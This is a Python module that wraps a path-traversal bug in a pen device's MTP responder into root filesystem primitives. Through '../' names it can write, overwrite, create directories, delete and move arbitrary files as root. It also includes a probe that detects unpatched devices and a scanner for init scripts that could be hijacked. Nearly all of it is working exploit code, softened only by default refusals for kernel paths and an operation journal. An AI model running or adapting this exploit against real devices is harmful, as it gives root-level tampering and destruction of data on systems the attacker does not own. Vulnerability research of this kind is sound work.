"""Root filesystem primitives built on the MTP path traversal.

The pen's responder joins "<parent folder>/<name>" without sanitising, so a
name of "../../../../tmp/x" writes outside the exported storage - as root.
That single bug gives a whole set of primitives, not just "create one marker":

  write    create or truncate+overwrite any file the daemon can open
  mkdir    create any directory
  delete   unlink any file (the handle is obtained by truncating it first)
  move     rename an in-storage file to any path on the same filesystem
  exists   non destructive existence oracle (mkdir probe + cleanup)
  stat     size/mtime of anything we hold a handle for

Everything that can destroy data refuses by default and is journalled.
"""
import hashlib
import json
import os
import posixpath
import time

import mtpproto as P

DANGEROUS_PREFIXES = ('/dev/', '/proc/', '/sys/', '/boot', '/dev', '/proc', '/sys')


class Refused(Exception):
    pass


class RootFs:
    def __init__(self, client, storage=None, ups=8, journal=None, allow_dangerous=False):
        self.c = client
        self.storage = storage if storage is not None else client.storage_ids()[0]
        self.ups = ups
        self.allow_dangerous = allow_dangerous
        self.journal_path = journal
        self._probe_seq = 0
        self.ops = []

    # -- traversal name ---------------------------------------------------
    def traverse(self, target):
        """Turn an absolute device path into a name the responder will mis-join."""
        target = '/' + target.strip('/')
        ups = self.ups
        while ups > 1 and ups * 3 + len(target) + 1 > P.MAX_NAME_CHARS:
            ups -= 1
        return '../' * ups + target.lstrip('/')

    def _check(self, target, what):
        if not target.startswith('/'):
            raise Refused('%s: path must be absolute on the device: %r' % (what, target))
        if not self.allow_dangerous and target.startswith(DANGEROUS_PREFIXES):
            raise Refused('%s: %s is a device/kernel path; pass --allow-dangerous if you really mean it'
                          % (what, target))

    def _record(self, **entry):
        entry['ts'] = time.strftime('%Y-%m-%dT%H:%M:%S')
        self.ops.append(entry)
        if self.journal_path:
            with open(self.journal_path, 'a', encoding='utf-8') as fh:
                fh.write(json.dumps(entry, ensure_ascii=False) + '\n')

    # -- capability self check -------------------------------------------
    def selfcheck(self, levels=3):
        """Is the traversal there at all? Distinguishes a patched responder from a live one."""
        result = {'in_storage': False, 'traversal': False, 'attempts': []}
        self._probe_seq += 1
        local = '.mtproot-selfcheck-%d' % self._probe_seq
        try:
            handle = self.c.make_folder(self.storage, P.ROOT, local)
            self.c.delete_object(handle)
            result['in_storage'] = True
        except P.MtpError as exc:
            result['attempts'].append({'name': local, 'code': exc.code})
            return result
        for level in range(1, levels + 1):
            name = '../' * level + 'mtproot-selfcheck-%d-%d' % (self._probe_seq, level)
            try:
                handle = self.c.make_folder(self.storage, P.ROOT, name)
            except P.MtpError as exc:
                result['attempts'].append({'name': name, 'code': exc.code})
                continue
            self.c.delete_object(handle)
            result['traversal'] = True
            result['levels'] = level
            break
        return result

    # -- non destructive oracle ------------------------------------------
    def _mkdir_probe(self, target):
        """Try to create the directory; report whether it was already there."""
        name = self.traverse(target)
        try:
            handle = self.c.make_folder(self.storage, P.ROOT, name)
        except P.MtpError as exc:
            if exc.code in (P.R_ACCESS_DENIED, P.R_OBJECT_WRITE_PROTECTED):
                return 'blocked'
            raise
        self.c.delete_object(handle)
        return 'absent'

    def _writable(self, directory):
        self._probe_seq += 1
        probe = posixpath.join(directory, '.mtproot-probe-%d' % self._probe_seq)
        return self._mkdir_probe(probe) == 'absent'

    def exists(self, target):
        """True / False / None (unknown: the parent is not writable or not a directory)."""
        self._check(target, 'exists')
        parent = posixpath.dirname(target) or '/'
        if not self._writable(parent):
            return None
        return self._mkdir_probe(target) == 'blocked'

    def resolve(self, target):
        """Walk the path top down and report where it stops existing."""
        self._check(target, 'resolve')
        parts = [p for p in target.split('/') if p]
        current, deepest = '', '/'
        for part in parts:
            current += '/' + part
            if self._mkdir_probe(current) == 'absent':
                return {'exists': False, 'first_missing': current, 'deepest_existing': deepest}
            deepest = current
        return {'exists': True, 'first_missing': None, 'deepest_existing': deepest}

    # -- mutations --------------------------------------------------------
    def write(self, target, data, force=False):
        """Create or overwrite a file. Refuses to truncate an existing file unless forced."""
        self._check(target, 'write')
        state = self.exists(target)
        if state is True and not force:
            raise Refused('write: %s already exists and would be truncated; pass --force if that is intended' % target)
        name = self.traverse(target)
        handle = self.c.send_object_info(self.storage, P.ROOT, name, len(data))
        self.c.send_object(data)
        info = self.c.object_info(handle)
        if info['size'] != len(data):
            raise Refused('write: %s ended up %d bytes, expected %d' % (target, info['size'], len(data)))
        self._record(op='write', target=target, bytes=len(data),
                     sha256=hashlib.sha256(data).hexdigest(), handle=handle, existed=state)
        return handle

    def mkdir(self, target):
        self._check(target, 'mkdir')
        handle = self.c.make_folder(self.storage, P.ROOT, self.traverse(target))
        self._record(op='mkdir', target=target, handle=handle)
        return handle

    def delete(self, target, force=False):
        """Unlink a file. The responder truncates it first, so the content is gone either way."""
        self._check(target, 'delete')
        state = self.exists(target)
        if state is False:
            raise Refused('delete: %s does not exist' % target)
        if state is None and not force:
            raise Refused('delete: cannot confirm %s exists; pass --force' % target)
        try:
            handle = self.c.send_object_info(self.storage, P.ROOT, self.traverse(target), 0)
        except P.MtpError as exc:
            raise Refused('delete: %s cannot be opened as a file (%s) - directories cannot be deleted this way'
                          % (target, exc)) from exc
        self.c.delete_object(handle)
        self._record(op='delete', target=target, handle=handle, existed=state, content_recoverable=False)
        return handle

    def move(self, handle, target):
        """Rename an in-storage object to any path on the same filesystem (mode preserved)."""
        self._check(target, 'move')
        self.c.rename(handle, self.traverse(target))
        self._record(op='move', handle=handle, target=target)
        return target

    def truncate(self, handle, offset):
        self.c.truncate_object(handle, offset)
        self._record(op='truncate', handle=handle, offset=offset)

    # -- reads ------------------------------------------------------------
    def stat(self, handle):
        return self.c.object_info(handle)

    def read(self, handle):
        return self.c.get_object(handle)

    def tree(self, parent=P.ROOT, path='', depth=0, max_depth=8):
        """List the exported storage. This is the only read channel that needs no root."""
        out = []
        if depth > max_depth:
            return out
        for handle in self.c.object_handles(self.storage, parent):
            info = self.c.object_info(handle)
            full = path + '/' + info['name']
            out.append({'path': full, 'handle': handle, 'size': info['size'], 'folder': info['is_folder']})
            if info['is_folder']:
                out.extend(self.tree(handle, full, depth + 1, max_depth))
        return out

    def find_hook_candidates(self, limit=64 * 1024):
        """Look inside the exported storage for scripts that the stock init would run."""
        hits = []
        for item in self.tree():
            if item['folder'] or item['size'] > limit or item['size'] == 0:
                continue
            if not item['path'].lower().endswith(('.sh', '.rc', '.conf', '.txt', '')):
                continue
            try:
                text = self.read(item['handle']).decode('utf-8', 'replace')
            except (P.MtpError, OSError):
                continue
            for needle in ('/userdata/', 'init.d', 'run_test', 'S99', 'ota'):
                if needle in text:
                    hits.append({'path': item['path'], 'matched': needle})
                    break
        return hits
